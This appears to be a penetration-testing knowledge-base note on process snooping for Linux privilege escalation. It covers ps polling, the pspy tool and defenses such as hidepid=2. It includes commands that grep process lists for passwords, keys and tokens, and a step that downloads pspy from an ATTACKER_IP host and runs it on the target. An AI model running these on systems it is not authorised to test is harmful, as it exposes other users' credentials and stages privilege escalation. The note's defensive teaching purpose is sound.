---
title: "Process Snooping"
created: 2026-11-01
updated: 2026-12-25
type: technique
tags: [technique, privesc, linux, enumeration]
---

Observing running processes to discover hidden cron jobs, background scripts, and secrets passed as command-line arguments. On a default system any user can see every process's full command line, even root's, because `/proc/<pid>/cmdline` is world-readable.

---

## Why It Matters

Automated enumeration tools take a snapshot — they show what's configured *right now*. But short-lived processes (cron jobs, backup scripts, periodic tasks) start and exit in milliseconds. If you only check `/etc/crontab` and `/etc/cron.d/`, you miss anything launched by root's personal crontab, systemd timers, or wrapper scripts in `/root/`.

Process snooping fills that gap by watching what actually executes over time.

---

## Polling Approach

The simplest method — repeatedly run `ps` and look for interesting processes:

```bash
ps aux
ps aux | grep -i pass
ps aux | grep -i key
ps aux | grep -i token
watch -n 1 'ps aux'
```

**Limitation:** polling has gaps. A process that starts and exits between your checks is invisible. The faster it runs, the more likely you miss it.

---

## Event-Driven Approach: pspy

pspy solves the polling problem. Instead of repeatedly scanning, it sets **inotify watches** on commonly accessed directories (`/usr`, `/tmp`, `/etc`, `/home`, `/var`, `/opt`). When filesystem activity is detected, it immediately scans `/proc` to catch the new process before it exits. Starting a program almost always touches a library in `/usr`, which is what triggers the scan.

![A root job of 40 milliseconds falls between two ps calls one second apart. pspy is triggered by the library access and reads /proc in time](../../Attachments/figures/process-snooping-timeline.svg)

This works because process metadata in `/proc` is briefly visible to all users during a process's lifetime — pspy doesn't bypass any permissions, it just reacts fast enough. It can still miss a very short process, so let it run for several minutes.

```bash
./pspy64
```

| Flag | Purpose |
|------|---------|
| `-p` | Print commands (on by default) |
| `-f` | Print file system events as well |
| `-i 1000` | Also scan `/proc` every 1000 ms |
| `-r DIR` | Watch this directory and everything below it |

Output shows UID, PID, timestamp, and full command for every process it catches:

```
2026/11/16 01:06:11 CMD: UID=0  PID=1682 | /bin/bash /root/run-backup.sh
2026/11/16 01:06:11 CMD: UID=0  PID=1684 | tar -czf /var/backup/syslog.tar.gz /var/log/syslog
```

### What to Look For

- **UID=0 processes** calling scripts outside `/root/` — if the script is world-writable, that's a direct privesc
- **Credentials in arguments** — database passwords, API keys, tokens visible in the command line
- **Patterns** — processes that repeat on a schedule reveal hidden cron jobs or loops
- **Scripts calling other scripts** — the parent may be locked down but the child might be writable

### Getting pspy on Target

```bash
# On attacker: serve the binary
python3 -m http.server 8000

# On target: download and run
wget http://ATTACKER_IP:8000/pspy64
chmod +x pspy64
./pspy64
```

`pspy32` and `pspy64` are static builds of about 4 MB that run almost anywhere. `pspy32s` and `pspy64s` are about 1 MB, but need libc on the target.

---

## Defense

- Never pass secrets as command-line arguments — they're visible to all users via `/proc`
- Use environment variables, config files with `chmod 600`, or a secrets manager instead. `/proc/<pid>/environ` is readable only by the process owner and root
- Mount `/proc` with `hidepid=2` to hide other users' processes, for example `mount -o remount,hidepid=2 /proc`. pspy then only sees your own. Test it first, since some monitoring and session services expect to read `/proc`

---

## Related Notes

- [[Linux Processes]] — what `/proc` shows, and to whom
- [[Automated Enumeration Tools]] — LinPEAS, LinEnum, and other scanners
- [[Exploiting Crontab]] — exploiting cron jobs once found
- [[Methodology]] — where process snooping fits in enumeration

## References

- [pspy project page](https://github.com/DominicBreuker/pspy)
